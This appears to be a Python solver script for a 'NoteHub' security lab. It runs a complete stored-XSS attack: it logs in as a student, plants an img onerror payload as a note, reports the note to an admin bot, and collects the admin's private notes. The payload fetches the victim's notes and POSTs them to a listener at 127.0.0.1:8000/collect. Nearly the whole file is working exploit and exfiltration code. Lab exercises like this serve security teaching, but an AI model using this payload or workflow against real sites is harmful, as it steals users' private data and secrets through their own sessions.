#!/usr/bin/env python3
"""
Automated solver for the NoteHub lab. Stdlib only (no pip installs).

  python3 solve.py [base_url] [listener_url]
  defaults: http://localhost:5000  http://localhost:8000

It logs in as the student, stores the XSS payload as a note, reports it to the
admin bot, then polls the attacker's collector until the admin's private notes
(with the production secrets) arrive.
"""
import http.cookiejar
import json
import sys
import time
import urllib.parse
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:5000"
LISTENER = sys.argv[2] if len(sys.argv) > 2 else "http://localhost:8000"

PAYLOAD = (
    "<img src=x onerror=\"fetch('/api/notes')"
    ".then(r=>r.json())"
    ".then(d=>fetch('http://127.0.0.1:8000/collect',"
    "{method:'POST',body:JSON.stringify(d)}))\">"
)

cj = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))


def req(path, data=None, form=False):
    url = BASE + path
    if data is None:
        return opener.open(url).read().decode()
    if form:
        body = urllib.parse.urlencode(data).encode()
        headers = {"Content-Type": "application/x-www-form-urlencoded"}
    else:
        body = json.dumps(data).encode()
        headers = {"Content-Type": "application/json"}
    return opener.open(urllib.request.Request(url, body, headers)).read().decode()


print("[*] Logging in as student ...")
req("/login", {"username": "student", "password": "student123"}, form=True)

print("[*] Storing the XSS payload as a note ...")
req("/api/notes", {"title": "Hey admin, please take a look", "content": PAYLOAD})

notes = json.loads(req("/api/notes"))
note = next(n for n in notes if n["content"] == PAYLOAD)
print(f"[*] Payload stored as note id {note['id']}")

print("[*] Reporting it to the admin bot ...")
req("/api/report", {"note_id": note["id"]})

print("[*] Waiting for the admin's browser to exfiltrate ...")
stolen = None
for _ in range(20):
    time.sleep(1)
    loot = urllib.request.urlopen(LISTENER + "/").read().decode()
    for line in loot.splitlines():            # each exfil body is one JSON array
        line = line.strip()
        if not line.startswith("["):
            continue
        try:
            notes = json.loads(line)
        except ValueError:
            continue
        admin_notes = [n for n in notes if n.get("user_id") == 1]
        if admin_notes:
            stolen = admin_notes
            break
    if stolen:
        break

if stolen:
    print("\n[+] Stole the admin's private notes via the admin's own session:")
    for n in stolen:
        print(f"      {n.get('title')!r}")
        print(f"        -> {n.get('content')}")
    sys.exit(0)
print("\n[-] Nothing yet. Check the collector at", LISTENER, "and the logs.")
sys.exit(1)
